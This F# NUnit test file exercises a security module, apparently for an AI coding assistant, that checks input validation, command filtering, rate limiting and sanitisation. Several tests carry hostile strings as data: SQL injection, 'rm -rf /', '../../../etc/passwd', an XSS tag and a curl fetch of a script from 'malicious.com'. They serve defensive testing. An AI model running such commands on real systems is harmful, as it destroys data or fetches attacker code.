namespace Samay.Brain.Tests

open System
open System.IO
open NUnit.Framework
open Samay.Brain
open Samay.Brain.Types
open Samay.Brain.Security

[<TestFixture>]
type SecurityTests() =
    
    let testLogger = 
        { new ILogger with
            member _.Log(message) = printfn "Test Log: %s" message
            member _.LogInformation(message) = printfn "Test Info: %s" message
            member _.LogWarning(message) = printfn "Test Warning: %s" message
            member _.LogError(message) = printfn "Test Error: %s" message }

    [<Test>]
    member this.``Input validation should reject SQL injection patterns``() =
        let settings = Security.defaultSecuritySettings
        let maliciousInput = "SELECT * FROM users; DROP TABLE users; --"
        
        let result = Security.validateUserInput settings maliciousInput
        
        match result with
        | Security.Invalid reason -> Assert.That(reason, Does.Contain("SQL patterns"))
        | Security.Valid -> Assert.Fail("Should have rejected SQL injection pattern")

    [<Test>]
    member this.``Input validation should reject command injection patterns``() =
        let settings = Security.defaultSecuritySettings
        let maliciousInput = "test && rm -rf /"
        
        let result = Security.validateUserInput settings maliciousInput
        
        match result with
        | Security.Invalid reason -> Assert.That(reason, Does.Contain("command injection"))
        | Security.Valid -> Assert.Fail("Should have rejected command injection pattern")

    [<Test>]
    member this.``Input validation should reject path traversal attempts``() =
        let settings = Security.defaultSecuritySettings
        let maliciousInput = "../../../etc/passwd"
        
        let result = Security.validateUserInput settings maliciousInput
        
        match result with
        | Security.Invalid reason -> Assert.That(reason, Does.Contain("Path traversal"))
        | Security.Valid -> Assert.Fail("Should have rejected path traversal attempt")

    [<Test>]
    member this.``Input validation should reject script injection patterns``() =
        let settings = Security.defaultSecuritySettings
        let maliciousInput = "<script>alert('xss')</script>"
        
        let result = Security.validateUserInput settings maliciousInput
        
        match result with
        | Security.Invalid reason -> Assert.That(reason, Does.Contain("script patterns"))
        | Security.Valid -> Assert.Fail("Should have rejected script injection pattern")

    [<Test>]
    member this.``Input validation should reject oversized input``() =
        let settings = Security.defaultSecuritySettings
        let oversizedInput = String.replicate (settings.MaxInputLength + 1) "a"
        
        let result = Security.validateUserInput settings oversizedInput
        
        match result with
        | Security.Invalid reason -> Assert.That(reason, Does.Contain("too long"))
        | Security.Valid -> Assert.Fail("Should have rejected oversized input")

    [<Test>]
    member this.``Input validation should accept clean input``() =
        let settings = Security.defaultSecuritySettings
        let cleanInput = "Please explain this function in the file test.fs"
        
        let result = Security.validateUserInput settings cleanInput
        
        Assert.That(result, Is.EqualTo(Security.Valid))

    [<Test>]
    member this.``File path validation should reject disallowed extensions``() =
        let settings = Security.defaultSecuritySettings
        let executablePath = "/tmp/malicious.exe"
        
        let result = Security.validateFilePath settings executablePath
        
        match result with
        | Security.Invalid reason -> Assert.That(reason, Does.Contain("not allowed"))
        | Security.Valid -> Assert.Fail("Should have rejected disallowed file extension")

    [<Test>]
    member this.``File path validation should reject paths outside allowed directories``() =
        let settings = Security.defaultSecuritySettings
        let disallowedPath = "/etc/passwd"
        
        let result = Security.validateFilePath settings disallowedPath
        
        match result with
        | Security.Invalid reason -> Assert.That(reason, Does.Contain("outside allowed directories"))
        | Security.Valid -> Assert.Fail("Should have rejected path outside allowed directories")

    [<Test>]
    member this.``File path validation should accept valid paths``() =
        let settings = Security.defaultSecuritySettings
        let validPath = "/home/user/project/test.fs"
        
        let result = Security.validateFilePath settings validPath
        
        Assert.That(result, Is.EqualTo(Security.Valid))

    [<Test>]
    member this.``Command validation should reject destructive commands``() =
        let settings = Security.defaultSecuritySettings
        let destructiveCommand = "rm -rf /"
        
        let result = Security.validateCommand settings destructiveCommand
        
        match result with
        | Security.Invalid reason -> Assert.That(reason, Does.Contain("Destructive file operations"))
        | Security.Valid -> Assert.Fail("Should have rejected destructive command")

    [<Test>]
    member this.``Command validation should reject privilege escalation``() =
        let settings = Security.defaultSecuritySettings
        let privilegeCommand = "sudo rm file.txt"
        
        let result = Security.validateCommand settings privilegeCommand
        
        match result with
        | Security.Invalid reason -> Assert.That(reason, Does.Contain("Privilege escalation"))
        | Security.Valid -> Assert.Fail("Should have rejected privilege escalation")

    [<Test>]
    member this.``Command validation should reject network operations``() =
        let settings = Security.defaultSecuritySettings
        let networkCommand = "curl http://malicious.com/script.sh"
        
        let result = Security.validateCommand settings networkCommand
        
        match result with
        | Security.Invalid reason -> Assert.That(reason, Does.Contain("Network operations"))
        | Security.Valid -> Assert.Fail("Should have rejected network operation")

    [<Test>]
    member this.``Command validation should reject command chaining``() =
        let settings = Security.defaultSecuritySettings
        let chainedCommand = "ls && rm file.txt"
        
        let result = Security.validateCommand settings chainedCommand
        
        match result with
        | Security.Invalid reason -> Assert.That(reason, Does.Contain("Command chaining"))
        | Security.Valid -> Assert.Fail("Should have rejected command chaining")

    [<Test>]
    member this.``Command validation should accept safe commands``() =
        let settings = Security.defaultSecuritySettings
        let safeCommand = "dotnet build"
        
        let result = Security.validateCommand settings safeCommand
        
        Assert.That(result, Is.EqualTo(Security.Valid))

    [<Test>]
    member this.``Rate limiter should enforce request limits``() =
        let rateLimiter = Security.createRateLimiter 3
        let userId = "test-user"
        
        // First 3 requests should succeed
        for i in 1..3 do
            let result = Security.checkRateLimit rateLimiter userId
            Assert.That(result, Is.EqualTo(Security.Valid))
        
        // 4th request should be rate limited  
        let result = Security.checkRateLimit rateLimiter userId
        match result with
        | Security.Invalid _ -> Assert.Pass()
        | Security.Valid -> Assert.Fail("Should have been rate limited")

    [<Test>]
    member this.``Rate limiter should allow requests for different users``() =
        let rateLimiter = Security.createRateLimiter 2 // 2 requests per minute
        let user1 = "user1"
        let user2 = "user2"
        
        // Both users should be able to make requests
        let result1 = Security.checkRateLimit rateLimiter user1
        let result2 = Security.checkRateLimit rateLimiter user2
        
        Assert.That(result1, Is.EqualTo(Security.Valid))
        Assert.That(result2, Is.EqualTo(Security.Valid))

    [<Test>]
    member this.``Sanitize input should remove dangerous characters``() =
        let dangerousInput = "<script>alert('xss')</script>\x00\x01test"
        let sanitized = Security.sanitizeInput dangerousInput
        
        Assert.That(sanitized, Does.Not.Contain("<script>"))
        Assert.That(sanitized, Does.Not.Contain("\x00"))
        Assert.That(sanitized, Does.Contain("test"))

    [<Test>]
    member this.``Sanitize input should limit length``() =
        let longInput = String.replicate 15000 "a"
        let sanitized = Security.sanitizeInput longInput
        
        Assert.That(sanitized.Length, Is.LessThanOrEqualTo(10000))

    [<Test>]
    member this.``Comprehensive validation should validate complete user request``() =
        let settings = Security.defaultSecuritySettings
        let userId = "test-user"
        let action = "refactor"
        let cleanInput = "Please refactor this function"
        let validFilePath = Some "/home/user/test.fs"
        
        let result = Security.validateUserRequest settings testLogger userId action cleanInput validFilePath
        
        Assert.That(result, Is.EqualTo(Security.Valid))

    [<Test>]
    member this.``Comprehensive validation should log audit events``() =
        let settings = Security.defaultSecuritySettings
        let userId = "test-user"
        let action = "test-action"
        let input = "test input"
        let filePath = None
        
        // This should create audit log entries
        let result = Security.validateUserRequest settings testLogger userId action input filePath
        
        Assert.That(result, Is.EqualTo(Security.Valid))
        // In a real test, we would capture and verify log output

    [<Test>]
    member this.``File size validation should reject oversized files``() =
        // Create a temporary file for testing
        let tempFile = Path.GetTempFileName()
        try
            // Write content that exceeds the limit
            let settings = { Security.defaultSecuritySettings with MaxFileSize = 100L }
            File.WriteAllText(tempFile, String.replicate 200 "a")
            
            let result = Security.validateFileSize settings tempFile
            
            match result with
            | Security.Invalid reason -> Assert.That(reason, Does.Contain("exceeds maximum"))
            | Security.Valid -> Assert.Fail("Should have rejected oversized file")
        finally
            if File.Exists(tempFile) then File.Delete(tempFile)

    [<Test>]
    member this.``File size validation should accept normal sized files``() =
        // Create a temporary file for testing
        let tempFile = Path.GetTempFileName()
        try
            let settings = Security.defaultSecuritySettings
            File.WriteAllText(tempFile, "small content")
            
            let result = Security.validateFileSize settings tempFile
            
            Assert.That(result, Is.EqualTo(Security.Valid))
        finally
            if File.Exists(tempFile) then File.Delete(tempFile)

    [<Test>]
    member this.``Security audit events should be created correctly``() =
        let event = Security.createAuditEvent "test-user" "test-action" "test-resource" true "test details"
        
        Assert.That(event.UserId, Is.EqualTo("test-user"))
        Assert.That(event.Action, Is.EqualTo("test-action"))
        Assert.That(event.Resource, Is.EqualTo("test-resource"))
        Assert.That(event.Success, Is.True)
        Assert.That(event.Details, Is.EqualTo("test details"))
        Assert.That(event.Timestamp, Is.GreaterThan(DateTimeOffset.UtcNow.AddSeconds(-5))) 